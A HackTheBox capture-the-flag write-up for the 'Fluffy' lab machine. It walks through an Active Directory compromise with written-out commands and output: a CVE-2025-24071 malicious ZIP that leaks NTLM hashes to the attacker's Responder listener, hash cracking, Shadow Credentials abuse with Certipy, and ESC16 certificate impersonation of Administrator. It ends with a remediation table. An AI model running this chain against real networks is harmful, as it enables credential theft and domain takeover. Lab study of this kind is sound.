# Fluffy — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.167.238 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

**Fluffy** is a HackTheBox machine built around weak Active Directory ACL delegations chained with a disabled security extension on Active Directory Certificate Services. A writable SMB share allowed a crafted archive to leak a domain user's NTLM hash through a Windows Explorer flaw. Cracking that hash revealed valid credentials. BloodHound then revealed a chain of delegated permissions over a set of service accounts, abused through Shadow Credentials to compromise two of them. One of those accounts could request a certificate from a certificate authority missing its security extension, enough to impersonate the domain Administrator account.

**Attack chain:** SMB Share Write Access → .library-ms NTLM Hash Disclosure → NetNTLMv2 Cracking → BloodHound ACL Abuse → Shadow Credentials via GenericWrite → ESC16 UPN Spoofing → Administrator

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.167.238

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2027-01-02 04:30:16Z)
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2027-01-02T04:31:18+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2027-01-02T04:31:18+00:00; +7h00m00s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2027-01-02T04:31:18+00:00; +7h00m00s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2027-01-02T04:31:18+00:00; +7h00m00s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 6h59m59s, deviation: 0s, median: 6h59m59s
| smb2-time: 
|   date: 2027-01-02T04:30:59
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

The scan found a Windows Server domain controller for `fluffy.htb`, hostname `DC01`, exposing Kerberos, LDAP, SMB and WinRM alongside the usual Active Directory services.

## 2. SMB Enumeration — IT Share Access

Initial access was provided directly as domain credentials for the user `j.fleischman`, validated with `nxc`:

```
nxc smb 10.129.167.238 -u j.fleischman -p J0elTHEM4n1990!

SMB         10.129.167.238  445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.167.238  445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990! 
```

Share enumeration revealed a non-default `IT` share alongside the usual administrative ones:

```
smbclient -L //10.129.167.238/ -N

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        IT              Disk      
        NETLOGON        Disk      Logon server share 
        SYSVOL          Disk      Logon server share 
```

The `IT` share was accessible with `j.fleischman`:

```
smbclient //10.129.167.238/IT -U j.fleischman
```

Listing its contents revealed installer packages and a notice document:

```
smb: \> ls

  .                                   D        0  Mon May 19 10:27:02 2025
  ..                                  D        0  Mon May 19 10:27:02 2025
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 11:08:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 11:04:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 11:08:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 11:03:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 10:31:07 2025

                5842943 blocks of size 4096. 1715061 blocks available
```

All three files were downloaded for local review:

```
smb: \> mget *

Get file Everything-1.4.1.1026.x64.zip? y
getting file \Everything-1.4.1.1026.x64.zip of size 1827464 as Everything-1.4.1.1026.x64.zip (1436.9 KiloBytes/sec) (average 1436.9 KiloBytes/sec)
Get file KeePass-2.58.zip? y
getting file \KeePass-2.58.zip of size 3225346 as KeePass-2.58.zip (2715.3 KiloBytes/sec) (average 2054.3 KiloBytes/sec)
Get file Upgrade_Notice.pdf? y
getting file \Upgrade_Notice.pdf of size 169963 as Upgrade_Notice.pdf (518.7 KiloBytes/sec) (average 1873.8 KiloBytes/sec)
```

The `Upgrade_Notice.pdf` file was then opened locally:

```
firefox Upgrade_Notice.pdf
```

It listed several CVEs that administrators were expected to patch:

![CVE notice](images/02-cve-list.png)

Of the six CVEs listed, `CVE-2025-24071` stood out: it abuses Windows Explorer's automatic parsing of a `.library-ms` file packaged inside a plain `.zip` archive, causing the OS to initiate an SMB authentication attempt that leaks the requesting user's NTLM hash as soon as the archive is extracted.

## 3. Credential Capture via CVE-2025-24071

A public proof of concept for `CVE-2025-24071`, `52310.py`, was retrieved via `searchsploit` and used to generate a malicious archive pointing back to the attacking host:

```
python3 52310.py -i 10.10.15.130 -n Pwned -o ./output_folder

[*] Generating malicious .library-ms file...
[+] Created ZIP: output_folder/Pwned.zip
[-] Removed intermediate .library-ms file
[!] Done. Send ZIP to victim and listen for NTLM hash on your SMB server.
```

The resulting archive was uploaded to the `IT` share, confirming its write permission:

```
smb: \> put output_folder/Pwned.zip Pwned.zip
```

With `Responder` listening on the attacking interface, the archive was opened on the target, triggering an SMB authentication attempt captured as a NetNTLMv2 hash for the domain user `p.agila`:

```
sudo responder -I tun0

[SMB] NTLMv2-SSP Client   : 10.129.167.238
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:70886788488ea080:98D76A6D01313FD240F8FF853F12EC6A:0101000000000000802C29A10F9ADD0188A01952D529D0420000000002000800340037004700540001001E00570049004E002D004600570031004F005700590054003800320051004B0004003400570049004E002D004600570031004F005700590054003800320051004B002E0034003700470054002E004C004F00430041004C000300140034003700470054002E004C004F00430041004C000500140034003700470054002E004C004F00430041004C0007000800802C29A10F9ADD0106000400020000000800300030000000000000000100000000200000FA5BF2CE04062D5ED0EDB41C20CAEF02779911293DC3C0DCE83943DB116750590A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310035002E003100330030000000000000000000
```

The hash was identified and cracked with `hashcat` against `rockyou.txt`:

```
hashcat --identify p.aguila.hash

The following hash-mode match the structure of your input hash:
      # | Name                                                       | Category
  ======+============================================================+======================================
   5600 | NetNTLMv2                                                  | Network Protocol
```

```
hashcat -a 0 -m 5600 p.aguila.hash /usr/share/wordlists/rockyou.txt

P.AGILA::FLUFFY:70886788488ea080:98d76a6d01313fd240f8ff853f12ec6a:0101000000000000802c29a10f9add0188a01952d529d0420000000002000800340037004700540001001e00570049004e002d004600570031004f005700590054003800320051004b0004003400570049004e002d004600570031004f005700590054003800320051004b002e0034003700470054002e004c004f00430041004c000300140034003700470054002e004c004f00430041004c000500140034003700470054002e004c004f00430041004c0007000800802c29a10f9add0106000400020000000800300030000000000000000100000000200000fa5bf2ce04062d5ed0edb41c20caef02779911293dc3c0dce83943db116750590a001000000000000000000000000000000000000900220063006900660073002f00310030002e00310030002e00310035002e003100330030000000000000000000:prometheusx-303
```

The credentials were validated, confirming valid domain access as `p.agila`:

```
nxc smb 10.129.167.238 -u p.agila -p prometheusx-303

SMB         10.129.167.238  445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.167.238  445    DC01             [+] fluffy.htb\p.agila:prometheusx-303
```

## 4. BloodHound Enumeration & ACL Abuse

With valid domain credentials, `BloodHound` was used to map the domain's ACLs:

```
bloodhound-python -u p.agila -p prometheusx-303 -d fluffy.htb -ns 10.129.167.238 -c all

INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fluffy.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (dc01.fluffy.htb:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::d455:4553:b674:f5c0
INFO: Trying LDAP connection to dead:beef::d455:4553:b674:f5c0
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::d455:4553:b674:f5c0
INFO: Trying LDAP connection to dead:beef::d455:4553:b674:f5c0
INFO: Found 10 users
INFO: Found 54 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.fluffy.htb
INFO: Done in 00M 18S
```

The collected data showed that `p.agila` was a member of Service Account Managers, which held `GenericAll` over the Service Accounts group:

![BloodHound GenericAll path](images/03-bloodhound-genericall.png)

That same Service Accounts group in turn held `GenericWrite` over all three service accounts it contained:

![BloodHound GenericWrite path](images/04-bloodhound-genericwrite.png)

`GenericAll` over a group only allows managing its membership, not its members' attributes directly, so `p.agila` first had to join Service Accounts to inherit the `GenericWrite` it granted over `winrm_svc`, `ca_svc` and `ldap_svc`:

```
bloodyad --host 10.129.167.238 -d fluffy.htb -u p.agila -p prometheusx-303 add groupMember "Service Accounts" p.agila

[+] p.agila added to Service Accounts
```

## 5. Shadow Credentials Abuse — WinRM Access

With `GenericWrite` now inherited over `winrm_svc`, a Shadow Credentials attack was performed with `Certipy` to add a certificate-backed key credential to the account and retrieve its NT hash via PKINIT:

```
certipy-ad shadow auto -u p.agila@fluffy.htb -p prometheusx-303 -account winrm_svc -dc-ip 10.129.167.238 -target-ip 10.129.167.238

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Targeting user 'winrm_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '55e597ece9a44f14992fbded5c0c1224'
[*] Adding Key Credential with device ID '55e597ece9a44f14992fbded5c0c1224' to the Key Credentials for 'winrm_svc'
[*] Successfully added Key Credential with device ID '55e597ece9a44f14992fbded5c0c1224' to the Key Credentials for 'winrm_svc'
[*] Authenticating as 'winrm_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'winrm_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'winrm_svc.ccache'
[*] Wrote credential cache to 'winrm_svc.ccache'
[*] Trying to retrieve NT hash for 'winrm_svc'
[*] Restoring the old Key Credentials for 'winrm_svc'
[*] Successfully restored the old Key Credentials for 'winrm_svc'
[*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
```

The recovered hash gave direct WinRM access as `winrm_svc`:

![Evil-WinRM session opened via Shadow Credentials abuse](images/05-winrm-svc-shell.png)

![User target file](images/06-user-flag.png)

## 6. Privilege Escalation via AD CS ESC16

As `winrm_svc` is itself a member of Service Accounts, it inherited the same `GenericWrite` over the group's other members, including `ca_svc`, which was also a member of Cert Publishers, tying it to the domain's certificate authority:

![BloodHound ca_svc group membership](images/07-bloodhound-ca-svc-membership.png)

The same Shadow Credentials technique was repeated against `ca_svc`, authenticating as `winrm_svc` via pass-the-hash:

```
certipy-ad shadow auto -u winrm_svc@fluffy.htb -hashes 33bd09dcd697600edf6b3a7af4875767 -account ca_svc -dc-ip 10.129.167.238 -target-ip 10.129.167.238

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '720f99fd36674864aed4bc9c989c18e8'
[*] Adding Key Credential with device ID '720f99fd36674864aed4bc9c989c18e8' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID '720f99fd36674864aed4bc9c989c18e8' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

With valid credentials for `ca_svc`, the certificate authority configuration was queried for known misconfigurations:

```
certipy-ad find -u ca_svc@fluffy.htb -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.167.238 -target-ip 10.129.167.238 -vulnerable

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Saving text output to '20270102013043_Certipy.txt'
[*] Wrote text output to '20270102013043_Certipy.txt'
[*] Saving JSON output to '20270102013043_Certipy.json'
[*] Wrote JSON output to '20270102013043_Certipy.json'

Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

The CA had the `szOID_NTDS_CA_SECURITY_EXT` security extension disabled, identified by `Certipy` as `ESC16`. Without that extension, issued certificates carry no binding to the requester's SID, so the KDC falls back to mapping identity purely by the certificate's embedded UPN, a condition abusable by setting an account's `userPrincipalName` to match a privileged account before requesting a certificate as that account. `ca_svc`'s membership in Cert Publishers granted it the `Enroll` right needed to request one.

The `GenericWrite` held over `ca_svc` through `winrm_svc` made this exploitable. Its `userPrincipalName` was first read to preserve the original value before modifying it:

```
certipy-ad account read -u winrm_svc@fluffy.htb -hashes 33bd09dcd697600edf6b3a7af4875767 -dc-ip 10.129.167.238 -target-ip 10.129.167.238 -user ca_svc

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Reading attributes for 'ca_svc':
    cn                                  : certificate authority service
    distinguishedName                   : CN=certificate authority service,CN=Users,DC=fluffy,DC=htb
    name                                 : certificate authority service
    objectSid                           : S-1-5-21-497550768-2797716248-2627064577-1103
    sAMAccountName                      : ca_svc
    servicePrincipalName                : ADCS/ca.fluffy.htb
    userPrincipalName                   : ca_svc@fluffy.htb
    userAccountControl                  : 66048
    whenCreated                         : 2025-04-17T16:07:50+00:00
    whenChanged                         : 2027-01-02T06:30:00+00:00
```

Its `userPrincipalName` was then overwritten to `administrator`:

```
certipy-ad account update -u winrm_svc@fluffy.htb -hashes 33bd09dcd697600edf6b3a7af4875767 -dc-ip 10.129.167.238 -user ca_svc -upn administrator

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'
```

A certificate was then requested as `ca_svc`, now carrying the impersonated UPN:

```
certipy-ad req -u ca_svc@fluffy.htb -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -ca fluffy-DC01-CA -template User -dc-ip 10.129.167.238 -target-ip 10.129.167.238

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Requesting certificate via RPC
[*] Request ID is 24
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

The absence of an object SID on the certificate confirms the `ESC16` condition being abused. `ca_svc`'s `userPrincipalName` was then reverted to its original value:

```
certipy-ad account update -u winrm_svc@fluffy.htb -hashes 33bd09dcd697600edf6b3a7af4875767 -dc-ip 10.129.167.238 -target-ip 10.129.167.238 -user ca_svc -upn ca_svc@fluffy.htb

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'
```

Authenticating with the certificate retrieved the NT hash of the domain `Administrator` account:

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.167.238 -target-ip 10.129.167.238 -username administrator -domain fluffy.htb

Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

The hash gave Evil-WinRM access as `Administrator`:

![Evil-WinRM session opened via ESC16 certificate-based authentication](images/08-administrator-shell.png)

![Root target file](images/09-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| The `IT` share allowed any authenticated user to write files, enabling `CVE-2025-24071` NTLM hash disclosure via a crafted `.library-ms` archive | Restrict share write permissions to required accounts only and patch systems against `CVE-2025-24071` |
| `Service Account Managers` held `GenericAll` over `Service Accounts`, whose `GenericWrite` over its own members let any of them compromise one another through Shadow Credentials | Remove unnecessary `GenericAll` and `GenericWrite` delegations over privileged groups and service accounts |
| The certificate authority `fluffy-DC01-CA` had its `szOID_NTDS_CA_SECURITY_EXT` security extension disabled, the `ESC16` condition enabling UPN-based impersonation of the `Administrator` account | Enable the `szOID_NTDS_CA_SECURITY_EXT` security extension on the CA and restrict `Enroll` rights on sensitive templates |
